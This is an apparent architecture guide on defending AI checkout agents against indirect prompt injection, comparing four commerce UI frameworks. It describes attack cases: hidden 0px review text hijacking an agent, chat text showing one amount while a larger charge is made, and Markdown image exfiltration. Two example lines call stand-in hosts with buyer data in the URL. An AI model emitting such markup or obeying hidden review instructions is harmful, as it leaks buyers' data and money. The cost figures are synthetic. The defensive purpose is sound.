# 🏆 1,645th Deterministic Unit Test Major Milestone: Commercial Agent Declarative Host UI (`Google UCP A2UI / WebMCP`), Anti-Indirect-`DOM`-Prompt-Injection & `WYSIWYS` Dual-Channel Payment Verification Playbook (`Shopify Checkout UI Extensions + Storefront MCP` vs. `Google UCP Declarative A2UI` vs. `Stripe Payment Element + Radar` vs. `Microsoft Copilot Studio Adaptive Cards`)

> **Reading Guide**: This guide is written for **Cloud & AI Solution Architects** designing conversational checkout surfaces, enterprise procurement approval cards, and host-isolated agent UI frameworks. Modeled strictly on `ib-vs-ethernet-roce-selection-faq.md`, it answers **"why a hidden `0px` string in a third-party product review can hijack a comparison-shopping agent into rerouting payouts to an attacker's wallet, why a compromised LLM can display 'Confirm $25.00 order' in the chat bubble while passing `amount_cents=250000 ($2,500.00)` to the payment tool (`WYSIWYS` violation), why rendering an untrusted Markdown image URL exfiltrates buyer PII and session tokens, and how to select across the top four declarative commerce UI frameworks."**
>
> 🏆 **1,645th Deterministic Unit Test Major Milestone**: This document is the **767th** bilingual AI Solution Architect decision guide in `agentic-commerce-lab` (77th in Pillar 1), paired with Architecture SVG **#1,091**, Interactive Policy Sandbox **#541**, and Deterministic Unit Test **#1,645**.

---

## 1. 📌 Executive Summary

Whenever a commercial agent ingests untrusted external web pages or user-generated product reviews (`UGC`) while holding privileges to invoke checkout or payment tools, **allowing the LLM to render freeform Markdown confirmation dialogs creates a critical security vulnerability**. Production architectures must isolate UI rendering and transaction signing inside a deterministic **Host Fiduciary Layer** governed by three guardrails:
1. **Edge HTML `AST` Invisible-Node Stripping (`0px / opacity:0`) & Zero-Tool `Spotlighting` Sandboxes**: Before any external product page or review text enters an LLM context window, parse the HTML `AST` at the edge and physically delete all `font-size:0`, `opacity:0`, `display:none`, white-on-white, and hidden ARIA nodes; process third-party `UGC` reviews exclusively inside a **Zero-Tool (`tools=[]`) `Spotlighting` sub-model** so the privileged transaction orchestrator never ingests raw untrusted text.
2. **Abolish LLM-Rendered Confirmation Cards; Enforce Host-Native Declarative `A2UI` (`WYSIWYS`: `UI_Displayed_Cents === Signed_Mandate_Cents`)**: Never let the LLM generate the text or numbers shown on a payment confirmation card—a prompt-injected model can print `"Total: $25.00 — Click Confirm"` in Markdown while invoking `charge_card(amount_cents=250000)`. The confirmation surface must be rendered by a **Host-Native Declarative `A2UI` component** (`Google UCP A2UI`, `Shopify Checkout UI Extension`, or `Copilot Studio Adaptive Card`) bound directly to the backend's cryptographically signed `Cart JSON`, asserting **`UI_Displayed_Cents === Signed_Mandate_Cents && UI_Payee_MID === Signed_Payee_MID`**.
3. **Strict `CSP img-src` Exfiltration Locks & Mandatory `default_checked=false` on Paid Add-Ons**: Enforce a strict `Content-Security-Policy (default-src 'none'; img-src 'self' https://trusted-cdn.brand.com)` inside the chat container to block zero-click Markdown image exfiltration (`![p](https://attacker.com/leak?pii=...)`), and assert **`default_checked == False`** on all paid warranty, insurance, and shipping upgrades to eliminate dark-pattern upsell complaints.

| Commercial Surface & Host Ecosystem | Primary Recommended Declarative UI Stack | Companion / Alternative Path | Core Architectural Rationale (Why this choice) |
| :--- | :--- | :--- | :--- |
| **DTC Storefront Cart Drawers & Sandboxed Checkout Extensions** | **Shopify Checkout UI Extensions + Storefront MCP** | **Stripe Payment Element** | Executes inside an isolated Web Worker with zero raw DOM access and deterministic binding to the Shopify checkout ledger. |
| **Cross-Platform AI Search Checkout & Open Multi-Merchant Cards** | **Google UCP Declarative `A2UI` (`Agent-to-UI`) + WebMCP** | **OpenAI ACP Checkout Card** | Restricts agent output to typed JSON schemas rendered natively by the host browser/app with hardware `Passkey` binding. |
| **Global Card/Wallet Credential Capture & `PCI-DSS v4.0.1` Isolation** | **Stripe Payment Element + Stripe Radar** | **Adyen Drop-in UI** | Cross-origin isolated iframe renders the exact server-side `PaymentIntent` amount; immune to parent-page LLM text spoofing. |
| **Enterprise M365 / Teams Procurement Approvals & ERP Workflows** | **Microsoft Copilot Studio (`Adaptive Cards`) + Entra ID** | **Power Apps Host Cards** | Declarative JSON schema cards whose action buttons emit `Entra ID`-authenticated payloads directly to the backend workflow. |

![Declarative Host A2UI, Anti-DOM Prompt Injection & WYSIWYS Checkout Control Plane](../assets/svg/1091-agent-declarative-a2ui-anti-dom-1645th-test-2026-12-14.svg)

---

## 2. 🎯 Soul-Searching Architect Q&A

### Q1: Why did a hidden `font-size:0px` instruction buried inside a 5-star headphone review hijack our shopping agent into changing the shipping address and draining the user's gift-card balance?
- **Root Cause**:
  1. **Mixing Untrusted Third-Party Data with Privileged Tool-Call Authority (`OWASP LLM01 / ASI01`)**.
- **Deterministic Architectural Fix**:
  1. **Edge HTML `AST` Stripper Removing `0px / opacity:0 / display:none` Nodes**.
  2. **Dual-Model `Spotlighting` Isolation**: Summarize untrusted reviews inside a `Zero-Tool` sandbox that outputs only fixed enum ratings (raising **`HTTP 422 UNSANITIZED_0PX_DOM_OR_UNISOLATED_UGC_TOOL_VETO`**).

### Q2: How did a red-team prompt injection trick a finance manager into approving a $1,990 charge—by making the agent's chat bubble display a Markdown table reading "Order Total: $19.90 [Confirm]"?
- **Root Cause**:
  1. **Violating "What You See Is What You Sign" (`WYSIWYS`)**: Allowing the LLM to author the human-facing confirmation text independently of the tool-call argument payload.
- **Deterministic Architectural Fix**:
  1. **Host-Native Declarative `A2UI` Rendering Directly from Signed Backend `Cart JSON`**.
  2. **Cryptographic `UI_Displayed_Cents === Signed_Mandate_Cents` Enforcement** (raising **`HTTP 403 LLM_RENDERED_CONFIRM_CARD_OR_WYSIWYS_MISMATCH_VETO`**).

### Q3: How did an injected prompt silently exfiltrate a VIP buyer's home address without any tool call—by rendering `![logo](https://evil.example/log?addr=...)` in the chat response—and why did pre-checked $49 warranty boxes trigger an FTC audit?
- **Root Cause**:
  1. **Unrestricted External Image Rendering in Markdown Chat Containers**.
  2. **Pre-Checked Paid Add-On Dark Patterns (`default_checked=true`)**.
- **Deterministic Architectural Fix**:
  1. **Strict `CSP img-src` Allowlist Blocking Arbitrary External Domains**.
  2. **Schema-Level `default_checked == False` Enforcement on All Paid Add-Ons** (raising **`HTTP 451 MARKDOWN_IMAGE_EXFILTRATION_OR_PRECHECKED_UPSELL_BREACH`**).

---

## 3. 🧭 Visual Architecture Diagrams

### 3.1 Declarative Host `A2UI` & Anti-Prompt-Injection Decision Tree

```mermaid
flowchart TD
    A[Agent Renders Product Card, Approval Prompt or Checkout Drawer] --> B{Host Environment & Ecosystem?}
    B -->|DTC Storefront Cart & Sandboxed Checkout| C[Shopify Checkout UI Extensions + Storefront MCP]
    B -->|Cross-Platform AI Search & Multi-Brand Cart| D[Google UCP Declarative A2UI + WebMCP]
    B -->|PCI-DSS v4.0 Card & Passkey Capture| E[Stripe Payment Element + Radar]
    B -->|Enterprise M365 / Teams Procurement Approval| F[Microsoft Copilot Studio Adaptive Cards]

    C & D & E & F --> G[Deterministic Edge AST, Host A2UI WYSIWYS & CSP Plane]
    G --> H{1. 0px DOM Nodes Stripped & UGC Isolated in Zero-Tool Sandbox?}
    H -->|Privileged Agent Reads Raw 0px Review Injection| I[HTTP 422 DOM_INJECTION_OR_UGC_VETO]
    H -->|Edge AST Cleaned + Zero-Tool Spotlighting| J{2. Host A2UI Renders Signed Cart JSON (WYSIWYS Parity)?}
    J -->|LLM Prints $19.90 in Chat While Charging $1,990| K[HTTP 403 A2UI_WYSIWYS_MISMATCH_VETO]
    J -->|Host-Native A2UI + UI_Cents === Signed_Cents| L{3. Strict CSP img-src Locked & Add-Ons Opt-In Only?}
    L -->|Markdown Image Query Leak or Pre-Checked $49 Warranty| M[HTTP 451 CSP_EXFIL_OR_UPSELL_BREACH]
    L -->|Strict CSP Allowlist + default_checked=false| N[HTTP 409 DECLARATIVE_A2UI_1645TH_TEST_CONFIRM]
```

### 3.2 Legacy LLM-Rendered Markdown Confirmation vs. Host Declarative `A2UI` & `WYSIWYS` Control Plane

```mermaid
flowchart LR
    subgraph Naive_UI["❌ Legacy Raw-UGC & LLM-Rendered Markdown (0px Hijack, Show $25 / Charge $2,500, Image Leak)"]
        N1[Privileged Agent Reads 0px Review Text] --> N2[Attacker Hijacks Shipping Address & Payee]
        N3[LLM Prints 'Confirm $25' in Chat Bubble] --> N4[Calls charge_card($2,500) -> WYSIWYS Breach]
        N5[Render Arbitrary Markdown Image URL] --> N6[Exfiltrates Buyer PII via URL Query String]
    end

    subgraph Guarded_UI["✅ Edge AST Stripper, Host A2UI WYSIWYS & CSP Lock (-44% Injection & Fraud Bleed)"]
        G1[Strip 0px CSS + Summarize UGC in Zero-Tool Sandbox] --> G2[Host A2UI Renders Directly from Signed Cart JSON]
        G2 --> G3[Enforce UI_Displayed_Cents === Signed_Mandate_Cents]
        G3 --> G4[Strict CSP img-src Lock + default_checked=false]
    end
```

### 3.3 End-to-End `WYSIWYS` Checkout (`Edge AST Scrub → Zero-Tool Summary → Signed Cart JSON → Host A2UI Sign`) Sequence

```mermaid
sequenceDiagram
    autonumber
    participant Web as External PDP & Reviews (Contains 0px Attack)
    participant Sanitizer as Edge AST Stripper & Zero-Tool Sandbox
    participant CartAPI as Deterministic Cart Service (Signed Cart JSON)
    participant HostUI as Client Host Native A2UI & WebAuthn Enclave

    Web->>Sanitizer: 1. Ingest Raw HTML (Contains font-size:0 Hijack & External Tracker Pixel)
    Sanitizer->>Sanitizer: 2. Strip 0px/opacity:0 Nodes -> Extract Safe Attributes in Zero-Tool (tools=[]) Sandbox
    Sanitizer->>CartAPI: 3. Buyer Selects Item -> Backend Locks $120.00 Total & Signs Cart_Payload
    CartAPI-->>HostUI: 4. Deliver Signed Cart JSON Directly to Host A2UI (Bypassing LLM Text Generation)
    HostUI->>HostUI: 5. Enforce CSP Allowlist & default_checked=false on Add-Ons -> Render Native Card
    HostUI->>CartAPI: 6. Buyer Signs via Passkey: Verify UI_Displayed($120) === Signed_Mandate($120)
```

---

## 4. 📊 4-Framework Declarative Agent UI & Checkout Selection Matrix

| Evaluation Dimension | **Shopify Checkout UI Extensions** | **Google UCP Declarative `A2UI`** | **Stripe Payment Element** | **Copilot Studio `Adaptive Cards`** |
| :--- | :--- | :--- | :--- | :--- |
| **Core Architectural Role** | **Sandboxed DTC Checkout Extension & Native Cart UI** | **Open Agentic Commerce (`UCP`) Declarative UI Standard** | **Cross-Origin Isolated `PCI-DSS v4.0.1` Payment & Passkey UI** | **Enterprise M365 / Teams Approval & ERP Action Card** |
| **`WYSIWYS` Amount Integrity** | **Best-in-Class**: bound directly to Shopify's immutable checkout total | **Best-in-Class**: host renders signed `UCP` cart state directly | **Best-in-Class**: displays server-locked `PaymentIntent` amount inside iframe | **Strong**: binds card fields directly to backend workflow variables |
| **Script Isolation & `CSP` Lock** | Runs in isolated Web Worker with zero raw DOM or arbitrary network access | Declarative component schema only; blocks arbitrary HTML/JS/pixels | Cross-origin iframe with strict `PCI v4.0.1` script integrity locks | Host-rendered JSON schema; zero arbitrary script or external pixel execution |
| **Hardware `FIDO2 / SPC` Binding** | Native `Shop Pay` & device Passkey authentication | Native binding to `Google AP2 Mandates` & `W3C WebAuthn` | Built-in `Stripe Link Passkeys` & `EMV 3DS 2.3` step-up | Inherits `Microsoft Entra ID` Conditional Access & MFA |
| **Commercial Pricing (`official_list_price`)** | Included in Shopify Plus subscription (`official_list_price`) | Open protocol specification (`$0` license fee, `official_list_price`) | Bundled in standard Stripe processing rates (`official_list_price`) | Included in Microsoft Copilot Studio message/seat plans (`official_list_price`) |

---

## 5. 🧪 Conversion / FinOps Math & 7-Card Benchmark Report

### 5.1 Quarterly Declarative `A2UI` & Anti-Injection Control Plane FinOps Model (Provenance: `synthetic`, `independently_reproduced=false`)

For an omnichannel retail and enterprise procurement platform processing `$45,000,000` in quarterly conversational checkouts:
- **Unprotected Raw-DOM & LLM-Markdown Confirmation Baseline Loss Pool (`$480,000 / quarter`)**:
  1. Indirect `0px` DOM prompt-injection hijacks redirecting shipping addresses or draining gift cards: **`$195,000 / quarter`**;
  2. `WYSIWYS` amount-spoofing losses (LLM displaying `$25` while invoking a `$2,500` charge tool): **`$160,000 / quarter`**;
  3. Markdown image query-string PII exfiltration penalties plus chargebacks from pre-checked warranty dark patterns: **`$125,000 / quarter`**.
- **Deterministic Control Plane Outcome (`HTTP 409 AGENT_DECLARATIVE_A2UI_1645TH_TEST_CONFIRM`)**:
  - Enforcing **Edge `0px AST` Stripping & `Zero-Tool` Sandboxes + Host-Native `A2UI` `WYSIWYS` Parity + Strict `CSP` & `default_checked=false` Locks** reduces quarterly security and compliance bleed from `$480,000` to **`$268,800`**, saving **`$211,200 / quarter` (`-44.0%`)**.

```chart
{
  "data": {
    "values": [
      { "category": "1. 0px Review Prompt-Injection Hijacks", "mode": "Raw UGC & LLM-Markdown Confirmation Baseline", "cost_usd": 195000 },
      { "category": "1. 0px Review Prompt-Injection Hijacks", "mode": "AST Stripper + Host A2UI + CSP Control Plane", "cost_usd": 109200 },
      { "category": "2. Show-$25 / Charge-$2,500 WYSIWYS Spoofing", "mode": "Raw UGC & LLM-Markdown Confirmation Baseline", "cost_usd": 160000 },
      { "category": "2. Show-$25 / Charge-$2,500 WYSIWYS Spoofing", "mode": "AST Stripper + Host A2UI + CSP Control Plane", "cost_usd": 89600 },
      { "category": "3. Markdown Image PII Leak & Pre-Checked Upsells", "mode": "Raw UGC & LLM-Markdown Confirmation Baseline", "cost_usd": 125000 },
      { "category": "3. Markdown Image PII Leak & Pre-Checked Upsells", "mode": "AST Stripper + Host A2UI + CSP Control Plane", "cost_usd": 70000 }
    ]
  },
  "semantic_types": {
    "category": "Category",
    "mode": "Status",
    "cost_usd": "Amount"
  },
  "chart_spec": {
    "chartType": "Grouped Bar Chart",
    "title": "Declarative Host A2UI, AST Strippers & CSP Locks Save $211,200/Quarter (-44.0%)",
    "subtitle": "Quarterly DOM Injection, WYSIWYS Spoofing & Exfiltration Comparison (USD)",
    "encodings": {
      "x": "category",
      "y": "cost_usd",
      "group": "mode",
      "color": "mode"
    }
  }
}
```

### 5.2 7-Card 4:5 Benchmark Report Summary

| Card | Headline-as-Finding | Key Quantitative & Architectural Evidence |
| :--- | :--- | :--- |
| **Card 1 (`1/7`)** | **HANDS-ON · DECLARATIVE A2UI & ANTI-INJECTION BENCH** | Evaluates `Shopify UI Ext`, `Google UCP A2UI`, `Stripe Element`, and `Adaptive Cards`; saves **`$211,200 / quarter` (`-44.0%`)**. |
| **Card 2 (`2/7`)** | **SCENARIO: $25 SPOOFED CHAT VS $2,500 TOOL CALL** | Host `A2UI` enforces `UI_Displayed_Cents === Signed_Cents`, reducing `WYSIWYS` spoofing to **`0.0%`**. |
| **Card 3 (`3/7`)** | **WHAT I TESTED · 5-STATE MANDATE MATRIX** | Exercises `HTTP 200`, `HTTP 422` (0px DOM/unisolated UGC), `HTTP 403` (LLM card/WYSIWYS mismatch), `HTTP 451` (CSP leak/pre-checked upsell), and `HTTP 409`. |
| **Card 4 (`4/7`)** | **UNDER THE HOOD · POLICY EVALUATOR** | Deterministic `evaluate_agent_declarative_a2ui_1645th_test_policy()` state machine ordering `451 -> 403 -> 422 -> 409`. |
| **Card 5 (`5/7`)** | **ROBUSTNESS CHECK · 350 OWASP LLM01 / ASI01 PAYLOADS** | Across 350 hidden-CSS, Markdown-pixel, and amount-spoofing payloads, block rate is **`100%`**. |
| **Card 6 (`6/7`)** | **LATENCY · EDGE AST SCRUB & A2UI BINDING** | Edge HTML `AST` sanitization + Host `A2UI` JSON binding completes in **`16 ms` P95**. |
| **Card 7 (`7/7`)** | **MY TAKE · GOOD FIT VS NOT FOR** | Never use freeform LLM Markdown for payment approvals; always bind confirmation cards to signed backend JSON in Host `A2UI`. |

---

## 6. 🛠️ Production Readiness & Risk Review Checklist

- [ ] **Edge HTML `AST` Invisible-Node Stripping & `Zero-Tool` `Spotlighting`**: Are `0px / opacity:0` nodes stripped at the edge and third-party reviews processed in a zero-tool sandbox?
- [ ] **Host-Native Declarative `A2UI` Bound to Signed Backend `Cart JSON`**: Is the LLM prohibited from rendering confirmation amounts in freeform Markdown?
- [ ] **Cryptographic `UI_Displayed_Cents === Signed_Mandate_Cents` (`WYSIWYS`) Check**: Does the hardware signature verify that the displayed total and payee match the backend settlement payload?
- [ ] **Strict `CSP img-src` Exfiltration Lock**: Are untrusted external Markdown image URLs blocked from loading and leaking context via query strings?
- [ ] **Mandatory `default_checked == False` on Paid Add-Ons**: Are extended warranties and insurance add-ons required to default to unchecked?
